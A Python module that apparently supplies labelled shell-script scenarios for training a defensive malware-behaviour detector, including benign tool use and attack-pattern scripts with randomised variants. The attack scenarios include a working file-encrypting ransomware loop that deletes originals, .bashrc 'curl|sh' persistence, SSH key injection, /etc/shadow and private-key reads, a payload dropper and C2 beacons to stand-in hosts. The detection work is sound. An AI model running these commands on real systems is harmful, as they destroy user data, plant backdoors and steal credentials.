"""Behaviour scenarios: the labelled training data for the dynamic model.

Every scenario runs standard, benign Unix tools (coreutils, openssl, tar, curl,
crontab, find, ...). What differs is *how* they are used. A scenario carries a
ground-truth label:
  - "benign"    : ordinary use (compress a file, read config, list a dir)
  - "malicious" : the same tools driven into a known attack *pattern* (encrypt a
                  whole document tree and delete originals = ransomware pattern;
                  periodic jittered beacons = C2; edit crontab = persistence)

No malware is authored: the maliciousness is in the behaviour pattern, which the
documented grammar in analyze.py recognises and the ML model learns. This keeps
the project defensive while still producing realistic malicious syscall traces.

Each scenario is (name, label, family, network, shell-script). The script runs
as the unprivileged `deploy` user inside the runner image.
"""
from __future__ import annotations

from dataclasses import dataclass


DOC = "/home/deploy/Documents"  # writable decoy copy, bind-mounted per run (VM-side staged)
WORK = "/home/deploy/scratch"   # tmpfs, writable


@dataclass
class Scenario:
    name: str
    label: str      # benign | malicious
    family: str     # ransomware | c2 | persistence | miner | evasion | recon | benign-*
    network: str    # none | sinkhole
    script: str

    def full_script(self) -> str:
        return self.script

# ---- BENIGN scenarios -------------------------------------------------------
BENIGN = [
    Scenario("ls_and_read", "benign", "benign-fileops", "none",
             f"ls -laR {DOC} >/dev/null; cat {DOC}/invoices/*.csv >/dev/null; head -c 100 {DOC}/reports/report_1.txt"),
    Scenario("tar_backup", "benign", "benign-archive", "none",
             f"cp -r {DOC} {WORK}/d; tar -czf {WORK}/backup.tgz -C {WORK} d; ls -l {WORK}/backup.tgz"),
    Scenario("gzip_logs", "benign", "benign-archive", "none",
             f"for f in {DOC}/reports/*.txt; do cp $f {WORK}/; done; gzip {WORK}/*.txt; ls {WORK} | head"),
    Scenario("sqlite_report", "benign", "benign-db", "none",
             f"cd {WORK}; sqlite3 app.db 'create table t(a,b); insert into t values(1,2),(3,4); select sum(a) from t;'"),
    Scenario("openssl_hash", "benign", "benign-crypto", "none",
             f"for f in {DOC}/invoices/*.csv; do openssl dgst -sha256 $f; done | head"),
    Scenario("find_grep", "benign", "benign-search", "none",
             f"find {DOC} -name '*.csv' | xargs grep -l Invoice | head; find {DOC} -size +4k | wc -l"),
    Scenario("curl_update_check", "benign", "benign-net", "sinkhole",
             "curl -s -m5 http://updates.internal/version -o /tmp/v && cat /tmp/v; echo fetched"),
    Scenario("python_compute", "benign", "benign-compute", "none",
             "python3 -c \"s=sum(i*i%97 for i in range(2000000)); print(s)\""),
    Scenario("config_read", "benign", "benign-config", "none",
             "cat /srv/app/.env; env | sort | head; cat /etc/hostname; whoami"),
    Scenario("text_pipeline", "benign", "benign-text", "none",
             f"cat {DOC}/invoices/*.csv | sort | uniq -c | awk '{{print $1}}' | sort -n | tail"),
]

# ---- MALICIOUS-PATTERN scenarios (benign tools, attack behaviour) -----------
MALICIOUS = [
    # ransomware: encrypt every document to a new extension, delete originals, drop note
    Scenario("ransom_encrypt_tree", "malicious", "ransomware", "none", f"""
        cd {DOC}
        K=$(openssl rand -hex 16)
        find . -type f ! -name '*.locked' | while read f; do
          openssl enc -aes-256-cbc -pbkdf2 -k "$K" -in "$f" -out "$f.locked" 2>/dev/null && rm -f "$f"
        done
        echo 'Your files are encrypted. Pay to recover. (SECBOX TEST)' > ./READ_ME_NOW.txt
        ls -R | head"""),
    # partial/intermittent encryption variant (touch many files quickly)
    Scenario("ransom_partial", "malicious", "ransomware", "none", f"""
        cd {DOC}
        find . -type f ! -name '*.enc' | while read f; do
          dd if="$f" bs=4096 count=1 2>/dev/null | openssl enc -aes-128-ctr -pbkdf2 -k key -out "$f.enc" 2>/dev/null
          mv -f "$f.enc" "$f"
        done
        echo done"""),
    # C2 beacon: periodic jittered check-ins to the sinkhole
    Scenario("c2_beacon_jitter", "malicious", "c2", "sinkhole", """
        for i in $(seq 1 8); do
          curl -s -m3 -A 'Mozilla/5.0' "http://cdn-telemetry.example.net/api/checkin?id=$RANDOM" -o /dev/null
          sleep 0.$((RANDOM % 9 + 1))
        done
        echo beaconed"""),
    # DGA-style: many distinct domain lookups
    Scenario("c2_dga_lookups", "malicious", "c2", "sinkhole", """
        for i in $(seq 1 15); do
          getent hosts "$(head -c6 /dev/urandom | od -An -tx1 | tr -d ' ').com" >/dev/null 2>&1
        done
        echo resolved"""),
    # download-and-exec dropper pattern (fetch from sinkhole, chmod, run)
    Scenario("dropper_fetch_exec", "malicious", "c2", "sinkhole", f"""
        cd {WORK}
        curl -s -m5 http://malware-cdn.example.com/payload -o stage2
        chmod +x stage2 2>/dev/null
        cp /bin/true ./stage2; ./stage2; echo dropped"""),
    # persistence: install a cron job + modify shell rc + add ssh key
    Scenario("persist_cron_rc", "malicious", "persistence", "none", """
        (crontab -l 2>/dev/null; echo '*/5 * * * * /home/deploy/.cache/upd') | crontab - 2>/dev/null || \
          echo '*/5 * * * * /home/deploy/.cache/upd' > /home/deploy/mycron
        echo 'curl -s http://x/u|sh' >> /home/deploy/.bashrc
        mkdir -p /home/deploy/.ssh; echo 'ssh-rsa AAAAB3Nz SECBOX' >> /home/deploy/.ssh/authorized_keys
        echo persisted"""),
    # miner: sustained CPU + connect to stratum port on sinkhole
    Scenario("miner_cpu_stratum", "malicious", "miner", "sinkhole", """
        (curl -s -m3 http://pool.example.com:3333 -o /dev/null &) 2>/dev/null
        end=$((SECONDS+8)); x=0; while [ $SECONDS -lt $end ]; do x=$(( (x*1103515245+12345) & 0x7fffffff )); done
        echo "mined $x" """),
    # environment profiling then conditional activity (evasion)
    Scenario("evasion_probe", "malicious", "evasion", "none", """
        uname -a; cat /proc/1/cgroup 2>/dev/null; ls -la /.dockerenv /run/.containerenv 2>/dev/null
        cat /sys/class/dmi/id/product_name 2>/dev/null; cat /proc/cpuinfo | grep -c hypervisor
        grep -qi -e docker -e gvisor -e qemu /proc/1/cgroup /proc/version 2>/dev/null && echo 'sandbox-detected, idling' || echo 'running payload'"""),
    # credential/recon: read sensitive-looking files, enumerate
    Scenario("recon_credentials", "malicious", "recon", "none", f"""
        cat /etc/shadow 2>/dev/null; cat /home/deploy/.ssh/id_rsa.decoy 2>/dev/null
        cat /srv/app/.env; find / -name 'id_rsa*' 2>/dev/null | head; ps aux 2>/dev/null | head
        echo reconned"""),
    # mass rename (another ransomware signal without crypto)
    Scenario("mass_rename", "malicious", "ransomware", "none", f"""
        cd {DOC}; find . -type f | while read f; do mv "$f" "$f.CRYPTED" 2>/dev/null; done; echo renamed"""),
]

ALL = BENIGN + MALICIOUS


# ---- variant generation ------------------------------------------------------
# Each scenario is expanded into many randomised variants so the dynamic model
# sees diversity (different counts, intervals, extensions, domains, tool flags)
# rather than one fixed trace per behaviour. Randomisation is seeded per variant
# for reproducibility. Variants never change a scenario's ground-truth label.
import random as _random


def _subst(script: str, rng) -> str:
    ext = rng.choice([".locked", ".enc", ".crypt", ".crypted", f".id-{rng.randint(1000,9999)}", ".R5A"])
    cipher = rng.choice(["aes-256-cbc", "aes-128-cbc", "aes-128-ctr", "aes-256-ctr", "camellia-128-cbc"])
    tld = rng.choice(["com", "net", "org", "info", "xyz", "top", "ru"])
    ua = rng.choice(["Mozilla/5.0", "curl/8.0", "Wget/1.21", "python-requests/2.31", "Go-http-client/1.1"])
    beacons = rng.randint(4, 12)
    sleep = rng.choice(["0.$((RANDOM%9+1))", "1", "0.5", "2"])
    port = rng.choice([80, 8080, 8443, 443, 8888])
    mport = rng.choice([3333, 4444, 5555, 7777, 14444])
    nfiles = rng.randint(8, 20)
    repl = {"{{EXT}}": ext, "{{CIPHER}}": cipher, "{{TLD}}": tld, "{{UA}}": ua,
            "{{BEACONS}}": str(beacons), "{{SLEEP}}": sleep, "{{PORT}}": str(port),
            "{{MPORT}}": str(mport), "{{N}}": str(nfiles), "{{RND}}": str(rng.randint(1, 1_000_000))}
    for k, v in repl.items():
        script = script.replace(k, v)
    return script


# parameterised templates (one per family); {{...}} filled per variant
TEMPLATES = {
    "ransomware": Scenario("ransom", "malicious", "ransomware", "none", f"""
        cd {DOC}; K=$(openssl rand -hex 16)
        find . -type f ! -name '*{{{{EXT}}}}' | while read f; do
          openssl enc -{{{{CIPHER}}}} -pbkdf2 -k "$K" -in "$f" -out "$f{{{{EXT}}}}" 2>/dev/null && rm -f "$f"
        done
        echo 'Files encrypted. Pay bitcoin. (SECBOX TEST {{{{RND}}}})' > ./RECOVER{{{{RND}}}}.txt; echo done"""),
    "c2": Scenario("c2", "malicious", "c2", "sinkhole", """
        for i in $(seq 1 {{BEACONS}}); do
          curl -s -m3 -A '{{UA}}' "http://telemetry-$i.sinkhole-c2.{{TLD}}:{{PORT}}/checkin?id={{RND}}$RANDOM" -o /dev/null
          sleep {{SLEEP}}
        done; echo beaconed"""),
    "persistence": Scenario("persist", "malicious", "persistence", "none", """
        echo '*/5 * * * * /home/deploy/.cache/u{{RND}}' > /home/deploy/mycron 2>/dev/null
        echo 'curl -s http://x.{{TLD}}/u|sh' >> /home/deploy/.bashrc 2>/dev/null
        mkdir -p /home/deploy/.ssh 2>/dev/null; echo 'ssh-rsa AAAA{{RND}} secbox' >> /home/deploy/.ssh/authorized_keys 2>/dev/null
        echo persisted"""),
    "miner": Scenario("miner", "malicious", "miner", "sinkhole", """
        curl -s -m3 "http://pool.mining.{{TLD}}:{{MPORT}}" -o /dev/null 2>/dev/null
        curl -s -m3 "stratum.{{TLD}}:{{MPORT}}" -o /dev/null 2>/dev/null
        end=$((SECONDS+6)); x={{RND}}; while [ $SECONDS -lt $end ]; do x=$(((x*1103515245+12345)&0x7fffffff)); done; echo mined $x"""),
    "evasion": Scenario("evasion", "malicious", "evasion", "none", """
        uname -a; cat /proc/1/cgroup /proc/self/cgroup 2>/dev/null; ls -la /.dockerenv /run/.containerenv 2>/dev/null
        cat /sys/class/dmi/id/product_name 2>/dev/null; grep -c hypervisor /proc/cpuinfo
        grep -qi -e docker -e gvisor -e qemu /proc/1/cgroup /proc/version 2>/dev/null && echo idling || echo payload{{RND}}"""),
    "recon": Scenario("recon", "malicious", "recon", "none", f"""
        cat /etc/shadow 2>/dev/null; cat /home/deploy/.ssh/id_rsa.decoy 2>/dev/null; cat /srv/app/.env
        find / -name 'id_rsa*' 2>/dev/null | head; ps aux 2>/dev/null | head; id; echo recon{{{{RND}}}}"""),
    "benign-archive": Scenario("barch", "benign", "benign-archive", "none", f"""
        cp -r {DOC} {WORK}/d{{{{RND}}}}; tar -czf {WORK}/b{{{{RND}}}}.tgz -C {WORK} d{{{{RND}}}}
        gzip -k {WORK}/d{{{{RND}}}}/reports/report_1.txt 2>/dev/null; ls -l {WORK} | head; echo ok"""),
    "benign-fileops": Scenario("bfile", "benign", "benign-fileops", "none", f"""
        ls -laR {DOC} >/dev/null; for f in {DOC}/invoices/*.csv; do wc -l "$f"; done | tail
        cat {DOC}/reports/report_{{{{N}}}}.txt 2>/dev/null | head -c 50; echo ok"""),
    "benign-crypto": Scenario("bcrypto", "benign", "benign-crypto", "none", f"""
        for f in {DOC}/invoices/*.csv; do openssl dgst -{{{{CIPHER}}}} "$f" 2>/dev/null; done | head
        openssl rand -hex {{{{N}}}}; echo ok"""),
    "benign-net": Scenario("bnet", "benign", "benign-net", "sinkhole", """
        curl -s -m5 "http://updates.internal.{{TLD}}/version" -o /tmp/v{{RND}} && cat /tmp/v{{RND}}; echo checked"""),
    "benign-compute": Scenario("bcomp", "benign", "benign-compute", "none", """
        python3 -c "print(sum(i*i%{{N}} for i in range({{RND}}0)))" 2>/dev/null || awk 'BEGIN{s=0;for(i=0;i<1000000;i++)s+=i%97;print s}'; echo ok"""),
    "benign-db": Scenario("bdb", "benign", "benign-db", "none", f"""
        cd {WORK}; sqlite3 app{{{{RND}}}}.db 'create table t(a,b); insert into t values({{{{N}}}},2),(3,4); select sum(a) from t;' ; echo ok"""),
}

FAMILY_MIX = {  # how many variants per family when generating the dataset
    "ransomware": 1.0, "c2": 1.0, "persistence": 1.0, "miner": 1.0, "evasion": 1.0, "recon": 1.0,
    "benign-archive": 1.0, "benign-fileops": 1.0, "benign-crypto": 1.0, "benign-net": 0.6,
    "benign-compute": 0.7, "benign-db": 0.7,
}


def gen_variants(per_family: int = 60, seed: int = 20251218):
    """Yield Scenario variants: per_family * (family weight) each."""
    out = []
    for fam, tmpl in TEMPLATES.items():
        n = max(1, round(per_family * FAMILY_MIX.get(fam, 1.0)))
        for i in range(n):
            rng = _random.Random(f"{seed}:{fam}:{i}")
            out.append(Scenario(f"{tmpl.name}_{i:03d}", tmpl.label, tmpl.family,
                                tmpl.network, _subst(tmpl.script, rng)))
    _random.Random(seed).shuffle(out)
    return out
